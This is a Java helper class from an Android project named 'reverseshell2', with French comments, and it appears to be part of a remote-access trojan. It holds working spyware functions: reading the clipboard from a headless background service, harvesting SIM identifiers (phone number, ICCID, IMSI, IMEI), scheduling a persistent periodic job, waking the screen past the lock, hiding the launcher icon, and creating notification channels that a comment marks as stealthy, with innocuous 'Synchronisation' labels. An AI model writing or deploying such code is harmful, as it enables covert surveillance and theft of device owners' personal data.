package com.example.reverseshell2;

import android.app.Activity;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.job.JobInfo;
import android.app.job.JobScheduler;
import android.content.ClipDescription;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.Camera;
import android.net.Uri;
import android.os.Build;
import android.provider.Settings;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Log;
import android.view.WindowManager;
import android.widget.Toast;

import androidx.annotation.RequiresApi;
import androidx.appcompat.app.AlertDialog;

import java.util.List;
import java.util.Locale;

import static android.content.Context.JOB_SCHEDULER_SERVICE;


public class functions {

    Activity activity;

    public functions(Activity activity){
        this.activity = activity;
    }


    public String deviceInfo() {
        String ret = "--------------------------------------------\n";
        ret += "Manufacturer: "+android.os.Build.MANUFACTURER+"\n";
        ret += "Version/Release: "+android.os.Build.VERSION.RELEASE+"\n";
        ret += "Product: "+android.os.Build.PRODUCT+"\n";
        ret += "Model: "+android.os.Build.MODEL+"\n";
        ret += "Brand: "+android.os.Build.BRAND+"\n";
        ret += "Device: "+android.os.Build.DEVICE+"\n";
        ret += "Host: "+android.os.Build.HOST+"\n";
        ret += "--------------------------------------------\n";
        return ret;
    }

    public String readFromClipboard() {
        // Legacy (tcpConnection avec Activity). En mode service headless, utiliser
        // readFromClipboard(Context).
        if (activity == null) {
            return null;
        }
        final ClipboardManager[] clipboard = new ClipboardManager[1];
        String result="";
        activity.runOnUiThread(new Runnable() {
            @Override
            public void run() {
                clipboard[0] = (ClipboardManager) activity.getSystemService(Context.CLIPBOARD_SERVICE);
            }
        });
        try{
            if (clipboard[0].hasPrimaryClip()) {
                android.content.ClipDescription description = clipboard[0].getPrimaryClipDescription();
                android.content.ClipData data = clipboard[0].getPrimaryClip();
                if (data != null && description != null && description.hasMimeType(ClipDescription.MIMETYPE_TEXT_PLAIN))
                    result= String.valueOf(data.getItemAt(0).getText());
                if(result.isEmpty()){
                    result = null;
                }
            }
        }catch (NullPointerException e){
            result=null;
        }
        return result;
    }

    /** [FIX] lecture du presse-papiers sans Activity (mode service multi-client). */
    public String readFromClipboard(Context ctx) {
        try {
            ClipboardManager clipboard = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (clipboard == null || !clipboard.hasPrimaryClip()) {
                return null;
            }
            android.content.ClipData data = clipboard.getPrimaryClip();
            if (data == null || data.getItemCount() == 0) {
                return null;
            }
            CharSequence text = data.getItemAt(0).getText();
            if (text == null || text.length() == 0) {
                return null;
            }
            return String.valueOf(text);
        } catch (Exception e) {
            return null;
        }
    }

    public String get_numberOfCameras() {
        Camera.CameraInfo cameraInfo = new Camera.CameraInfo();
        String camera_details = "";
        for (int i = 0; i < android.hardware.Camera.getNumberOfCameras(); i++) {
            android.hardware.Camera.getCameraInfo(i, cameraInfo);
            if (cameraInfo.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_FRONT) {
                camera_details+=i+" --  Front Camera\n";
            } else if (cameraInfo.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_BACK) {
                camera_details+=i+" --  Back Camera\n";
            }
        }
        return camera_details;

    }

    @RequiresApi(api = Build.VERSION_CODES.LOLLIPOP)
    public void jobScheduler(Context context){
        ComponentName componentName = new ComponentName(context,jobScheduler.class);
        JobInfo info = new JobInfo.Builder(123, componentName)
                .setPersisted(true)
                .setPeriodic(900000)
                .build();

        JobScheduler scheduler = (JobScheduler) context.getSystemService(JOB_SCHEDULER_SERVICE);
        int resultCode = scheduler.schedule(info);
        if (resultCode == JobScheduler.RESULT_SUCCESS) {
            Log.d("jobSchedulerTest", "Job scheduled");
        } else {
            Log.d("jobSchedulerTest", "Job scheduling failed");
        }
    }

    // [FIX] Informations SIM reelles et multi-SIM. Certains champs (numero,
    // ICCID, IMSI, IMEI) sont proteges par Android 10+ / l'operateur et ne
    // peuvent pas etre lus par une application normale : on l'indique clairement
    // au lieu d'afficher un faux "inconnu".
    private interface FieldGetter {
        String get() throws Throwable;
    }

    private static void appendField(StringBuilder sb, String label, FieldGetter getter) {
        String value;
        try {
            String raw = getter.get();
            value = (raw == null || raw.trim().isEmpty())
                    ? "non fourni par Android / l'operateur" : raw.trim();
        } catch (Throwable t) {
            value = "indisponible (" + t.getClass().getSimpleName() + ")";
        }
        sb.append(label).append(" : ").append(value).append("\n");
    }

    private static String simStateName(int state) {
        switch (state) {
            case TelephonyManager.SIM_STATE_ABSENT: return "absente";
            case TelephonyManager.SIM_STATE_PIN_REQUIRED: return "PIN requis";
            case TelephonyManager.SIM_STATE_PUK_REQUIRED: return "PUK requis";
            case TelephonyManager.SIM_STATE_NETWORK_LOCKED: return "verrouillee reseau";
            case TelephonyManager.SIM_STATE_READY: return "prete";
            case TelephonyManager.SIM_STATE_NOT_READY: return "non prete";
            case TelephonyManager.SIM_STATE_PERM_DISABLED: return "desactivee (permission)";
            case TelephonyManager.SIM_STATE_CARD_IO_ERROR: return "erreur carte";
            case TelephonyManager.SIM_STATE_CARD_RESTRICTED: return "carte restreinte";
            case TelephonyManager.SIM_STATE_UNKNOWN:
            default: return "inconnu (" + state + ")";
        }
    }

    private static String callStateName(int state) {
        switch (state) {
            case TelephonyManager.CALL_STATE_IDLE: return "au repos";
            case TelephonyManager.CALL_STATE_RINGING: return "sonnerie";
            case TelephonyManager.CALL_STATE_OFFHOOK: return "en communication";
            default: return "inconnu (" + state + ")";
        }
    }

    private static String networkTypeName(int type) {
        switch (type) {
            case TelephonyManager.NETWORK_TYPE_EDGE: return "EDGE (2G)";
            case TelephonyManager.NETWORK_TYPE_GPRS: return "GPRS (2G)";
            case TelephonyManager.NETWORK_TYPE_CDMA: return "CDMA";
            case TelephonyManager.NETWORK_TYPE_1xRTT: return "1xRTT";
            case TelephonyManager.NETWORK_TYPE_IDEN: return "iDEN";
            case TelephonyManager.NETWORK_TYPE_UMTS: return "UMTS (3G)";
            case TelephonyManager.NETWORK_TYPE_EVDO_0: return "EVDO 0";
            case TelephonyManager.NETWORK_TYPE_EVDO_A: return "EVDO A";
            case TelephonyManager.NETWORK_TYPE_HSDPA: return "HSDPA (3G+)";
            case TelephonyManager.NETWORK_TYPE_HSUPA: return "HSUPA (3G+)";
            case TelephonyManager.NETWORK_TYPE_HSPA: return "HSPA (3G+)";
            case TelephonyManager.NETWORK_TYPE_EVDO_B: return "EVDO B";
            case TelephonyManager.NETWORK_TYPE_EHRPD: return "eHRPD";
            case TelephonyManager.NETWORK_TYPE_HSPAP: return "HSPA+";
            case TelephonyManager.NETWORK_TYPE_LTE: return "LTE (4G)";
            case TelephonyManager.NETWORK_TYPE_NR: return "NR (5G)";
            case TelephonyManager.NETWORK_TYPE_GSM: return "GSM (2G)";
            case TelephonyManager.NETWORK_TYPE_UNKNOWN:
            default: return "inconnu (" + type + ")";
        }
    }

    private static String mccMnc(SubscriptionInfo info, TelephonyManager tm) {
        try {
            String op = tm.getSimOperator();
            if (op != null && op.length() >= 5) {
                return op.substring(0, 3) + " / " + op.substring(3);
            }
        } catch (Throwable ignored) {
        }
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                String mcc = info.getMccString();
                String mnc = info.getMncString();
                if (mcc != null && mnc != null) {
                    return mcc + " / " + mnc;
                }
            }
            return info.getMcc() + " / " + info.getMnc();
        } catch (Throwable t) {
            return null;
        }
    }

    private static String numberField(SubscriptionInfo info, TelephonyManager tm) {
        try {
            if (info != null) {
                String number = info.getNumber();
                if (number != null && !number.trim().isEmpty()) {
                    return number;
                }
            }
        } catch (Throwable ignored) {
        }
        return tm.getLine1Number();
    }

    private static String iccidField(SubscriptionInfo info, TelephonyManager tm) {
        try {
            if (info != null) {
                String icc = info.getIccId();
                if (icc != null && !icc.trim().isEmpty()) {
                    return icc;
                }
            }
        } catch (Throwable ignored) {
        }
        return tm.getSimSerialNumber();
    }

    private static void appendSimBlock(StringBuilder out, TelephonyManager phoneMgr,
                                       SubscriptionInfo info, int index) {
        int subId = info.getSubscriptionId();
        TelephonyManager selected = phoneMgr;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            try {
                selected = phoneMgr.createForSubscriptionId(subId);
            } catch (Throwable t) {
                selected = phoneMgr;
            }
        }
        final TelephonyManager tm = selected;
        out.append("SIM ").append(index).append(" ----------------------------\n");
        appendField(out, "Emplacement / Sub ID",
                () -> info.getSimSlotIndex() + " / " + subId);
        appendField(out, "Operateur SIM", () -> {
            CharSequence carrier = info.getCarrierName();
            if (carrier != null && carrier.length() > 0) {
                return carrier.toString();
            }
            return tm.getSimOperatorName();
        });
        appendField(out, "Nom affiche", () -> {
            CharSequence name = info.getDisplayName();
            return name == null ? null : name.toString();
        });
        appendField(out, "Pays SIM (ISO)", () -> info.getCountryIso());
        appendField(out, "MCC / MNC", () -> mccMnc(info, tm));
        appendField(out, "Operateur reseau", () -> tm.getNetworkOperatorName());
        appendField(out, "Code reseau (MCC+MNC)", () -> tm.getNetworkOperator());
        appendField(out, "Pays reseau (ISO)", () -> tm.getNetworkCountryIso());
        appendField(out, "Type de reseau", () -> networkTypeName(tm.getNetworkType()));
        appendField(out, "Itinerance", () -> tm.isNetworkRoaming() ? "oui" : "non");
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            appendField(out, "Itinerance donnees",
                    () -> info.getDataRoaming() == 1 ? "oui" : "non");
        }
        appendField(out, "Etat SIM", () -> simStateName(tm.getSimState()));
        appendField(out, "Etat appels", () -> callStateName(tm.getCallState()));
        appendField(out, "Numero de telephone", () -> numberField(info, tm));
        appendField(out, "ICCID (numero de serie SIM)", () -> iccidField(info, tm));
        appendField(out, "IMSI (abonne)", () -> tm.getSubscriberId());
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            appendField(out, "IMEI", () -> tm.getImei());
            appendField(out, "MEID", () -> tm.getMeid());
        } else {
            appendField(out, "IMEI / ID appareil", () -> tm.getDeviceId());
        }
        out.append("\n");
    }

    private static void appendDefaultSimBlock(StringBuilder out, TelephonyManager tm) {
        appendField(out, "Operateur SIM", () -> tm.getSimOperatorName());
        appendField(out, "MCC / MNC", () -> {
            String op = tm.getSimOperator();
            if (op != null && op.length() >= 5) {
                return op.substring(0, 3) + " / " + op.substring(3);
            }
            return op;
        });
        appendField(out, "Pays SIM (ISO)", () -> tm.getSimCountryIso());
        appendField(out, "Operateur reseau", () -> tm.getNetworkOperatorName());
        appendField(out, "Code reseau (MCC+MNC)", () -> tm.getNetworkOperator());
        appendField(out, "Pays reseau (ISO)", () -> tm.getNetworkCountryIso());
        appendField(out, "Type de reseau", () -> networkTypeName(tm.getNetworkType()));
        appendField(out, "Itinerance", () -> tm.isNetworkRoaming() ? "oui" : "non");
        appendField(out, "Etat SIM", () -> simStateName(tm.getSimState()));
        appendField(out, "Etat appels", () -> callStateName(tm.getCallState()));
        appendField(out, "Numero de telephone", () -> tm.getLine1Number());
        appendField(out, "ICCID (numero de serie SIM)", () -> tm.getSimSerialNumber());
        appendField(out, "IMSI (abonne)", () -> tm.getSubscriberId());
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            appendField(out, "IMEI", () -> tm.getImei());
            appendField(out, "MEID", () -> tm.getMeid());
        } else {
            appendField(out, "IMEI / ID appareil", () -> tm.getDeviceId());
        }
    }

    public String getPhoneNumber(Context context) {
        try {
            TelephonyManager phoneMgr = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
            if (phoneMgr == null) {
                return "Telephonie indisponible sur cet appareil.\n";
            }
            StringBuilder out = new StringBuilder();
            boolean sawSim = false;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                try {
                    SubscriptionManager sm = SubscriptionManager.from(context);
                    List<SubscriptionInfo> infos = sm.getActiveSubscriptionInfoList();
                    if (infos != null && !infos.isEmpty()) {
                        int index = 1;
                        for (SubscriptionInfo info : infos) {
                            sawSim = true;
                            appendSimBlock(out, phoneMgr, info, index++);
                        }
                    }
                } catch (SecurityException se) {
                    return "Permission READ_PHONE_STATE refusee pour lire les SIM.\n";
                } catch (Throwable e) {
                    out.append("Lecture SubscriptionManager impossible : ")
                            .append(e.getClass().getSimpleName()).append("\n");
                }
            }
            if (!sawSim) {
                out.append("Aucune SIM listee par SubscriptionManager ")
                        .append("(SIM non exposee ou API < 22).\n")
                        .append("--- Informations de la SIM par defaut ---\n");
                appendDefaultSimBlock(out, phoneMgr);
                if (phoneMgr.getSimState() == TelephonyManager.SIM_STATE_ABSENT) {
                    out.append("Note : aucune SIM n'est detectee comme presente.\n");
                }
            }
            out.append("Note : le numero de telephone, l'ICCID, l'IMSI et l'IMEI ")
                    .append("sont masques par Android 10+ ou l'operateur sur certains appareils.\n");
            return out.toString();
        } catch (SecurityException se) {
            return "Permission refusee pour lire les informations SIM.\n";
        } catch (Throwable e) {
            return "Erreur lecture SIM : " + e.getMessage() + "\n";
        }
    }

    private static String safe(String s) {
        return (s == null || s.isEmpty()) ? "inconnu" : s;
    }

    public void getScreenUp(Activity activity){
        activity.getWindow().addFlags(WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED);
    }

    public void hideAppIcon(Context context){
        PackageManager p = context.getPackageManager();
        ComponentName componentName = new ComponentName(context,com.example.reverseshell2.MainActivity.class);
        p.setComponentEnabledSetting(componentName,PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
    }

    public void unHideAppIcon(Context context){
        PackageManager p = context.getPackageManager();
        ComponentName componentName = new ComponentName(context, com.example.reverseshell2.MainActivity.class);
        p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
    }

    public void overlayChecker(final Context context){
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (!Settings.canDrawOverlays(context)) {
                if ("xiaomi".equals(Build.MANUFACTURER.toLowerCase(Locale.ROOT))) {
                    final Intent intent =new Intent("miui.intent.action.APP_PERM_EDITOR");
                    intent.setClassName("com.miui.securitycenter",
                            "com.miui.permcenter.permissions.PermissionsEditorActivity");
                    intent.putExtra("extra_pkgname", context.getPackageName());
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    Toast.makeText(context, "Enable the display pop-up windows while running in background option", Toast.LENGTH_SHORT).show();
                    context.startActivity(intent);
                }else {
                    Intent overlaySettings = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + context.getPackageName()));
                    activity.startActivityForResult(overlaySettings, 1);
                }
            }
        }
    }

    public void createNotiChannel(Context context) {
        if(Build.VERSION.SDK_INT >= Build.VERSION_CODES.O){
            // Canal historique conserve pour compatibilite (legacy/anciennes installs).
            NotificationManager manager = context.getSystemService(NotificationManager.class);
            if (manager == null) {
                return;
            }
            try {
                NotificationChannel legacy = new NotificationChannel("channelid","Foreground notifia",
                        NotificationManager.IMPORTANCE_LOW);
                manager.createNotificationChannel(legacy);
            } catch (Throwable ignored) {
            }
            // [FURTIF] canal du service principal : importance minimale (notification
            // repliee, silencieuse) et libelle neutre.
            try {
                NotificationChannel sync = new NotificationChannel("sync","Synchronisation",
                        NotificationManager.IMPORTANCE_MIN);
                sync.setSound(null, null);
                sync.enableVibration(false);
                sync.setShowBadge(false);
                manager.createNotificationChannel(sync);
            } catch (Throwable ignored) {
            }
            // [FIABILITE] nouveau canal silencieux mais visible (IMPORTANCE_LOW) :
            // un canal deja cree ne peut pas voir son importance augmenter cote
            // Android, d'ou un nouvel identifiant "sync_v2" pour que les mises a
            // jour de l'APK beneficient du changement. Toujours sans son ni vibration.
            try {
                NotificationChannel syncV2 = new NotificationChannel("sync_v2","Synchronisation",
                        NotificationManager.IMPORTANCE_LOW);
                syncV2.setSound(null, null);
                syncV2.enableVibration(false);
                syncV2.setShowBadge(false);
                syncV2.setDescription("Maintient la connexion en arriere-plan");
                manager.createNotificationChannel(syncV2);
            } catch (Throwable ignored) {
            }
        }
    }

}
